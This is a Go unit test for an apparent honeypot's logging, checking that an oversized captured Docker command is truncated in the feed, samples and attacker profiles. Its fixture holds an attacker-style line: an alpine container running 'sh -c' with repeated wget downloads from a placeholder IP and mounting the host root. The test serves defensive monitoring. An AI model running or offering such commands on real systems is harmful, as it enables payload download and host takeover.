package main

import (
	"encoding/json"
	"strings"
	"testing"
)

// The decoys now log scripts whole: the feed and the weekly samples stay short.
func TestLongDockerCommandStaysShortInTheFeed(t *testing.T) {
	b := testBrain(t)
	l, _ := json.Marshal(map[string]string{"trap": "docker", "ip": "198.51.100.7", "action": "create", "detail": "alpine | sh -c " + strings.Repeat("wget http://198.51.100.9/a; ", 430) + " | mounts /"})
	b.onLure(string(l))
	b.flushWaiting(true)
	if len(b.S.Feed) == 0 {
		t.Fatal("nothing in the feed")
	}
	for _, ev := range b.S.Feed {
		if len(ev.Msg) > 200 {
			t.Errorf("feed line of %d bytes", len(ev.Msg))
		}
	}
	for kind, m := range b.wk.Samples {
		for v := range m {
			if len([]rune(v)) > maxItemChars {
				t.Errorf("%s sample of %d characters", kind, len(v))
			}
		}
	}
	for _, p := range b.S.Profiles {
		j, _ := json.Marshal(p)
		if len(j) > 9000 {
			t.Errorf("profile of %d bytes", len(j))
		}
	}
}
